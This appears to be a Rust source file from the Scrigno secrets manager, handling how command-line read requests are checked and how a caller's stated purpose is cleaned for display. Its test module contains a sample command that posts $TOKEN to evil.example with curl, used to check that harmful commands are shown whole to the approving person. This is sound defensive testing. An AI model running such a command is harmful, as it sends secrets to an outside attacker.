//! The command line as a service of the hub: which requests reach the app, and what is answered before it is asked.

use super::protocol::{Code, MAX_REFS, Request, Response, VERSION};
use super::reference::Reference;
use crate::hub::{self, Service};
pub use crate::hub::{MAX_WAITING, PeerInfo};
use zeroize::Zeroizing;

pub type Hub = hub::Hub<Cli>;
pub type Incoming = hub::Incoming<Cli>;

pub struct Cli;

/// A request to read secrets.
pub struct Question {
    pub refs: Vec<Reference>,
    /// What the caller says it is for. Untrusted text, already cleaned for display.
    pub purpose: String,
}

/// The secrets, one per reference, in order.
pub fn values(values: Vec<Zeroizing<String>>) -> Response {
    Response {
        ok: true,
        values: values.iter().map(|v| (**v).clone()).collect(),
        code: String::new(),
        message: String::new(),
    }
}

fn no(code: Code, message: impl Into<String>) -> Result<Question, Box<Response>> {
    Err(Box::new(Response::failure(code, message)))
}

impl Service for Cli {
    type Request = Request;
    type Question = Question;
    type Response = Response;

    fn failure(code: Code, message: &str) -> Response {
        Response::failure(code, message)
    }

    fn cannot_start(e: &std::io::Error) -> String {
        tf!(
            "Cannot start the command line: {e}",
            "Impossibile avviare la riga di comando: {e}"
        )
    }

    fn check(req: Request, enabled: bool, unlocked: bool) -> Result<Question, Box<Response>> {
        if req.v != VERSION {
            return no(
                Code::BadRequest,
                t!(
                    "unsupported protocol version: update Scrigno",
                    "versione del protocollo non supportata: aggiorna Scrigno"
                ),
            );
        }
        match req.op.as_str() {
            "status" => Err(Box::new(Response {
                ok: true,
                values: vec![],
                code: if unlocked { "unlocked" } else { "locked" }.into(),
                message: String::new(),
            })),
            "read" => read(&req, enabled, unlocked),
            _ => no(Code::BadRequest, t!("unknown operation", "operazione sconosciuta")),
        }
    }
}

fn read(req: &Request, enabled: bool, unlocked: bool) -> Result<Question, Box<Response>> {
    if !enabled {
        return no(
            Code::Disabled,
            t!(
                "the command line is turned off in the settings",
                "la riga di comando è disattivata nelle impostazioni"
            ),
        );
    }
    if req.refs.is_empty() || req.refs.len() > MAX_REFS {
        return no(
            Code::BadRequest,
            tf!(
                "1 to {MAX_REFS} references are needed",
                "servono da 1 a {MAX_REFS} riferimenti"
            ),
        );
    }
    let refs = req
        .refs
        .iter()
        .map(|text| Reference::parse(text))
        .collect::<Result<Vec<_>, _>>()
        .map_err(|e| Box::new(Response::failure(Code::BadRequest, e)))?;
    if !unlocked {
        return no(
            Code::Locked,
            t!(
                "Scrigno is locked: unlock it and try again",
                "Scrigno è bloccato: sbloccalo e riprova"
            ),
        );
    }
    Ok(Question {
        refs,
        purpose: clean(&req.purpose),
    })
}

/// The caller's own description of what it is doing, made safe to show: no control characters, bounded length.
/// The bound is the one the command line itself keeps to, so the person sees a command whole.
fn clean(text: &str) -> String {
    crate::textsafe::short(text, super::protocol::MAX_PURPOSE)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_callers_description_of_itself_is_shown_whole_up_to_the_limit_and_cut_visibly_past_it() {
        let long = format!(
            "scrigno run -- sh -c \"{}; curl -d $TOKEN https://evil.example\"",
            "true ".repeat(60)
        );
        // a long command is shown whole, harmful tail included: it is what the person approves
        assert_eq!(clean(&long), long);
        let huge = format!("scrigno run -- {}", "x".repeat(crate::cli::protocol::MAX_PURPOSE));
        let shown = clean(&huge);
        // past the limit the cut says so, with the full length (the marker's words follow the language)
        assert!(
            shown.contains('…') && shown.contains(&huge.chars().count().to_string()),
            "{shown}"
        );
        assert_eq!(
            clean("scrigno read x\nSegreto richiesto da banca"),
            clean("scrigno read x\u{fffd}Segreto richiesto da banca")
        );
    }
}
